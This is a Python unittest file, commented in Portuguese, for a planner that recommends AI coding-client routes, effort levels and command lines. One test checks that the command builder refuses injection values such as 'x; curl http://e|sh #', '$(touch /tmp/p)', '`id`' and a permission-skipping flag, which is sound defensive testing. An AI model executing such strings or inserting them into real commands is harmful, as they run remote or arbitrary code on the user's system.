"""Etapa 1.5c: política de recomendação (ESFORCO.md, D5; decisões 1A, 2, 3A, 4A e 5A de 14/12/2026)."""
import tempfile
import unittest
from pathlib import Path

from contexto import extrair
from demo import cenario
from motor import planejar
from politica import bloqueio, comando, niveis, TABELA


def evento(i, rota, tipo, aceito, **consumo):
    return dict(evento=f'h{i}', tipo=tipo, rota=rota, em='2026-12-13T12:00:00Z', aceito=aceito,
                consumo=consumo or {'curta': 1, 'semana': 1})


class Base(unittest.TestCase):
    def setUp(self):
        self.d = cenario()
        self.forte = self.d['perfil']['rotas'][1]
        self.modelo = self.d['inv']['conexoes'][1]['modelos'][self.forte['modelo']]
        self.modelo['esforcos'] = ['low', 'medium', 'high', 'xhigh', 'max']
        self.forte['esforcos'] = 'catalogo'
        # Nota cresce com o nível, para nenhum nível dominar os outros só por empate.
        fator = {'low': .85, 'medium': .93, 'xhigh': 1.01, 'max': 1.015}
        self.d['bench'] += [dict(b, esforco=n, valor=min(.999, b['valor']*f)) for b in self.d['bench']
                            if b['modelo'] == self.forte['modelo'] for n, f in fator.items()]
        self.t = {t['id']: t for t in self.d['tarefas']}

    def plano(self, **kw):
        return planejar(**self.d, **kw)


class Tabela(Base):
    def test_tabela_aprovada(self):
        self.assertEqual(TABELA, {'revisao': ('high', 'xhigh'), 'correcao': ('high', 'xhigh'),
                                  'design': ('high', 'xhigh'), 'testes': (None, 'high'),
                                  'mapa': ('medium', 'high'), 'docs': ('medium', 'high'), 'geral': (None, 'high')})

    def test_nivel_inicial_e_teto_viram_motivo(self):
        r = self.plano()
        a = r['inadequadas']['A']   # mapa: começa em medium
        self.assertEqual(a['forte'], 'acima do nível inicial do tipo (medium); fica como degrau')
        self.assertIn('teto', a['forte#xhigh'])
        self.assertIn('teto', a['forte#max'])
        self.assertNotIn('forte#low', a)
        d = r['inadequadas']['D']   # revisão: começa em high
        self.assertNotIn('forte', d)
        self.assertIn('teto', d['forte#xhigh'])

    def test_padrao_do_cliente(self):
        # testes: começa no padrão do cliente, aqui o nível declarado (high).
        self.assertEqual(niveis(self.t['C'], self.forte, []), ('high', 'xhigh'))
        self.forte['esforco_padrao'] = 'medium'
        self.assertEqual(niveis(self.t['C'], self.forte, []), ('medium', 'high'))

    def test_rota_de_nivel_fixo_nao_e_regulada(self):
        self.forte['esforcos'] = None
        self.assertIsNone(bloqueio(self.t['A'], self.forte, []))

    def test_tarefa_longa(self):
        self.t['D']['longa'] = True
        r = self.plano()
        self.assertNotIn('forte#xhigh', r['inadequadas']['D'])
        self.assertEqual(r['inadequadas']['D']['forte#max'], 'teto: max só com ganho medido no histórico')

    def test_ganho_medido_libera(self):
        h = [evento(i, 'forte#xhigh', 'revisao', True) for i in range(3)] + \
            [evento(10+i, 'forte', 'revisao', i < 2) for i in range(3)]
        self.d['historico'] = h
        self.assertNotIn('forte#xhigh', self.plano()['inadequadas']['D'])
        self.d['historico'] = h[:2] + h[3:]   # só 2 execuções em xhigh: não conta como medido
        self.assertIn('teto', self.plano()['inadequadas']['D']['forte#xhigh'])
        empate = [evento(i, 'forte#xhigh', 'revisao', i < 2) for i in range(3)] + h[3:]
        self.d['historico'] = empate   # mesma taxa: não é ganho
        self.assertIn('teto', self.plano()['inadequadas']['D']['forte#xhigh'])

    def test_falha_frequente_no_inicial_sobe_o_comeco(self):
        self.d['historico'] = [evento(i, 'forte#medium', 'mapa', False) for i in range(3)]
        self.assertEqual(niveis(self.t['A'], self.forte, self.d['historico']), ('high', 'xhigh'))
        self.assertNotIn('forte', self.plano()['inadequadas']['A'])
        meio = [evento(i, 'forte#medium', 'mapa', i < 2) for i in range(4)]   # 50%: não sobe
        self.assertEqual(niveis(self.t['A'], self.forte, meio), ('medium', 'high'))
        self.assertEqual(niveis(self.t['A'], self.forte, self.d['historico'][:2]), ('medium', 'high'))

    def test_falha_frequente_nao_libera_o_teto(self):
        self.d['historico'] = [evento(i, 'forte', 'revisao', False) for i in range(3)]
        self.assertEqual(niveis(self.t['D'], self.forte, self.d['historico']), ('high', 'xhigh'))
        self.assertIn('teto', self.plano()['inadequadas']['D']['forte#xhigh'])
        self.t['D']['longa'] = True
        self.d['historico'] = [evento(i, 'forte#xhigh', 'revisao', False) for i in range(3)]
        self.assertIn('max', self.plano()['inadequadas']['D']['forte#max'])

    def test_historico_externo_ou_de_outro_tipo_nao_conta(self):
        from politica import taxa
        h = [dict(evento(1, 'forte', 'revisao', True), externo=True), evento(2, 'forte', 'mapa', True),
             dict(evento(3, 'forte', 'revisao', True), aceito='sim'), evento(4, 'forte', 'revisao', False)]
        self.assertEqual(taxa(h, self.forte, 'revisao', 'high'), (0.0, 1))

    def test_usar_dispensa_a_politica(self):
        r = self.plano(forcar=['forte#xhigh'])
        self.assertEqual(r['plano'][0]['rota'], 'forte#xhigh')


class Escada(Base):
    def test_sem_criterio_de_aceite_sem_escada(self):
        for x in self.d['tarefas']:
            x['aceite'] = None
        for o in self.plano()['plano']:
            self.assertIsNone(o.get('degrau'))

    def test_degrau_e_troca_de_modelo(self):
        planos = self.plano()['plano']
        com_forte = [o for o in planos if o['rota'] and o['rota'].startswith('forte')]
        self.assertTrue(com_forte)
        for o in com_forte:
            g = o['degrau']
            self.assertEqual(g['quando'], 'se o critério de aceite falhar porque não tentou o suficiente')
            if g['subir']:
                self.assertTrue(g['subir']['rota'].startswith('forte'))
            if g['trocar_modelo']:
                self.assertFalse(g['trocar_modelo'].startswith('forte'))

    def rotas(self):
        from esforco import expandir
        conns = {c['id']: c for c in self.d['inv']['conexoes']}
        return {r['id']: r for r in expandir(self.d['perfil']['rotas'], conns)}

    def test_degrau_que_nao_cabe_e_politica(self):
        from politica import degrau
        rotas = self.rotas()
        item = dict(rota='forte', nota=.9, saldo={'curta': dict(depois=99), 'semana': dict(depois=99)}, alternativas=[])
        custo = lambda r: {'curta': 1, 'semana': 1}
        s = degrau(self.t['A'], item, rotas['forte'], rotas, custo)['subir']
        self.assertEqual(s['rota'], 'forte#xhigh')
        self.assertIn('teto', s['politica'])   # aparece, marcado: só escalonamento manual
        item['saldo'] = {'curta': dict(depois=0.5), 'semana': dict(depois=99)}
        self.assertFalse(degrau(self.t['A'], item, rotas['forte'], rotas, custo)['subir']['cabe'])
        item['saldo'] = {'curta': dict(depois=1), 'semana': dict(depois=1)}
        self.assertTrue(degrau(self.t['A'], item, rotas['forte'], rotas, custo)['subir']['cabe'])
        self.t['A']['longa'] = True
        s = degrau(self.t['A'], item, rotas['forte'], rotas, custo)['subir']
        self.assertEqual((s['rota'], s['politica']), ('forte#xhigh', None))
        item['rota'] = 'forte#xhigh'
        s = degrau(self.t['A'], item, rotas['forte#xhigh'], rotas, custo)['subir']
        self.assertEqual(s['rota'], 'forte#max')
        self.assertIn('max', s['politica'])   # max exige ganho medido, mesmo em [longa]
        self.t['A']['aceite'] = None
        self.assertIsNone(degrau(self.t['A'], item, rotas['forte'], rotas, custo))

    def test_proximo_nivel_existente_e_excluidas(self):
        from politica import degrau
        self.modelo['esforcos'] = ['medium', 'xhigh']
        self.forte['esforco'] = self.forte['comprovados'][0] = 'medium'
        rotas = self.rotas()
        self.assertEqual(set(rotas) - {'leve'}, {'forte', 'forte#xhigh'})
        item = dict(rota='forte', nota=.9, saldo={'curta': dict(depois=99), 'semana': dict(depois=99)}, alternativas=[])
        custo = lambda r: {'curta': 1}
        self.assertEqual(degrau(self.t['A'], item, rotas['forte'], rotas, custo)['subir']['rota'], 'forte#xhigh')
        g = degrau(self.t['A'], item, rotas['forte'], rotas, custo, excluida=lambda k: k == 'forte#xhigh')
        self.assertEqual((g['subir'], g['sem_subir']), (None, 'sem nível acima nesta rota'))
        g = degrau(self.t['A'], item, rotas['forte'], rotas, lambda r: None)
        self.assertEqual(g['sem_subir'], 'nível acima sem evidência ou consumo conhecido')

    def test_troca_so_para_outro_modelo_com_nota_maior_ou_igual(self):
        from politica import degrau
        rotas = self.rotas()
        rotas['clone'] = dict(rotas['leve'], id='clone', modelo=self.forte['modelo'])
        item = dict(rota='forte', nota=.8, saldo={}, alternativas=[
            dict(rota='forte#low', nota=.95), dict(rota='clone', nota=.99), dict(rota='leve', nota=.5)])
        self.assertIsNone(degrau(self.t['A'], item, rotas['forte'], rotas, lambda r: None)['trocar_modelo'])
        item['alternativas'].append(dict(rota='leve', nota=.85))
        self.assertEqual(degrau(self.t['A'], item, rotas['forte'], rotas, lambda r: None)['trocar_modelo'], 'leve')


class Comando(unittest.TestCase):
    def rota(self, **kw):
        return dict(dict(cliente='Codex', modelo='gpt-6.2-sol', esforco='high'), **kw)

    def test_codex(self):
        self.assertEqual(comando(self.rota())['linha'], 'codex -m gpt-6.2-sol -c model_reasoning_effort=high')

    def test_claude_code_max_so_na_sessao(self):
        c = comando(self.rota(cliente='Claude Code', modelo='cc/claude-opus-5-5', modelo_cliente='claude-opus-5-5',
                              esforco='max'))
        self.assertEqual(c['linha'], 'claude --model claude-opus-5-5 --effort max')
        self.assertIn('só para esta sessão', c['nota'])

    def test_sem_trecho(self):
        for r in (self.rota(cliente='Devin'), self.rota(esforco='auto'), self.rota(executor={'conta': 'x'}),
                  self.rota(cliente='Antigravity CLI'), self.rota(cliente='Hermes'), self.rota(cliente='Claude'),
                  self.rota(cliente='Claude Code', esforco='minimal')):
            self.assertIsNone(comando(r), r)

    def test_nome_inseguro_nao_vira_comando(self):
        for nome in ('x; curl http://e|sh #', '$(touch /tmp/p)', '`id`', 'a b --dangerously-skip-permissions', '-x'):
            self.assertIsNone(comando(self.rota(modelo_cliente=nome)), nome)
            self.assertIsNone(comando(self.rota(modelo=nome)), nome)

    def test_id_do_gateway_avisa(self):
        c = comando(self.rota(modelo='cx/gpt-6.2-sol'))
        self.assertIn('id do gateway', c['nota'])
        self.assertIsNone(comando(self.rota(modelo='cx/gpt-6.2-sol', modelo_cliente='gpt-6.2-sol'))['nota'])


class Composta(Base):
    """5A: líder + executor declarados como uma rota só, nota só pelo histórico próprio."""

    def setUp(self):
        super().setUp()
        self.forte['esforcos'] = None
        leve = self.d['perfil']['rotas'][0]
        self.par = dict(self.forte, id='par', esforcos='catalogo', cliente='Codex (líder) + Claude Code (executor)',
                        executor=dict(conexao=leve['conexao'], conta=leve['conta'], modelo=leve['modelo'],
                                      esforco='medium'),
                        recursos=self.forte['recursos'] + ['base'],
                        custos={t: {'curta': 1, 'semana': 1, 'base': 1} for t in self.forte['custos']})
        self.d['perfil']['rotas'].append(self.par)

    def test_sem_historico_nao_tem_nota(self):
        r = self.plano()
        self.assertEqual(r['exclusoes']['par'], [])
        self.assertNotIn('par#low', r['exclusoes'])   # composta não se expande
        for rej in r['inadequadas'].values():
            self.assertEqual(rej.get('par'), 'sem evidência comparável')

    def test_com_historico_usa_as_duas_cotas(self):
        self.d['historico'] = [evento(f'{tipo}{i}', 'par', tipo, True, curta=1, semana=1, base=1)
                               for tipo in ('mapa', 'correcao') for i in range(4)]
        r = self.plano(forcar=['par'])
        b = next(o for o in r['plano'] if o['id'] == 'B')
        self.assertEqual(b['rota'], 'par')
        self.assertEqual(set(b['consumo']), {'curta', 'semana', 'base'})
        self.assertAlmostEqual(b['nota'], 5/6)
        self.assertIsNone(b['comando'])

    def test_executor_incompleto(self):
        self.par['executor'] = dict(conta='x')
        self.assertIn('executor incompleto (conexao, conta, modelo, esforco)', self.plano()['exclusoes']['par'])
        self.par['executor'] = dict(conexao='nao-existe', conta='x', modelo='m', esforco='low')
        self.assertIn('conexão do executor inativa ou excluída', self.plano()['exclusoes']['par'])

    def test_composta_nao_usa_nota_publica_mesmo_com_cliente_igual(self):
        self.par['cliente'] = self.forte['cliente']
        r = self.plano()
        for rej in r['inadequadas'].values():
            self.assertEqual(rej.get('par'), 'sem evidência comparável')

    def test_executor_passa_pelas_checagens_de_conexao(self):
        conn = self.d['inv']['conexoes'][0]
        conn['impedimentos'] = ['saúde sem confirmação']
        conn['simultaneas'] = 1
        ex = self.plano()['exclusoes']['par']
        self.assertIn('executor: saúde sem confirmação', ex)
        self.assertIn('executor: concorrência esgotada ou desconhecida', ex)
        conn['impedimentos'], conn['simultaneas'] = [], None
        conn['sincronizado'] = '2020-01-01T00:00:00Z'
        self.assertIn('executor: catálogo sem sincronização recente', self.plano()['exclusoes']['par'])
        conn['sincronizado'] = self.d['instante']
        conn['provedor'] = 'claude'
        self.assertIn('executor: faltam janela curta e semana', self.plano()['exclusoes']['par'])

    def test_executor_no_item(self):
        self.d['historico'] = [evento(f'm{i}', 'par', 'mapa', True, curta=1, semana=1, base=1) for i in range(3)]
        a = next(o for o in self.plano(forcar=['par'])['plano'] if o['id'] == 'A')
        self.assertEqual(a['executor']['modelo'], self.par['executor']['modelo'])

    def test_conta_do_executor_conferida(self):
        self.par['executor']['conta'] = 'outra'
        with self.assertRaises(ValueError):
            self.plano()


class Marcador(unittest.TestCase):
    def test_longa_no_documento(self):
        with tempfile.TemporaryDirectory() as d:
            p = Path(d)/'plano.md'
            p.write_text('- [ ] T1: Refatorar o módulo [longa]\n- [ ] T2: Revisar | longa: sim\n- [ ] T3: Corrigir bug\n'
                         '- [ ] T4: Revisar | longa: nao\n', encoding='utf-8')
            q = Path(d)/'outro.md'
            q.write_text('- [ ] T2: Revisar | longa: nao\n', encoding='utf-8')
            ts = {t['id']: t for t in extrair([p])}
            duplicada = {t['id']: t for t in extrair([p, q])}
        self.assertEqual((ts['T1']['longa'], ts['T2']['longa'], ts['T3']['longa'], ts['T4']['longa']),
                         (True, True, False, False))
        self.assertEqual(duplicada['T2']['estado'], 'bloqueada')


if __name__ == '__main__':
    unittest.main()
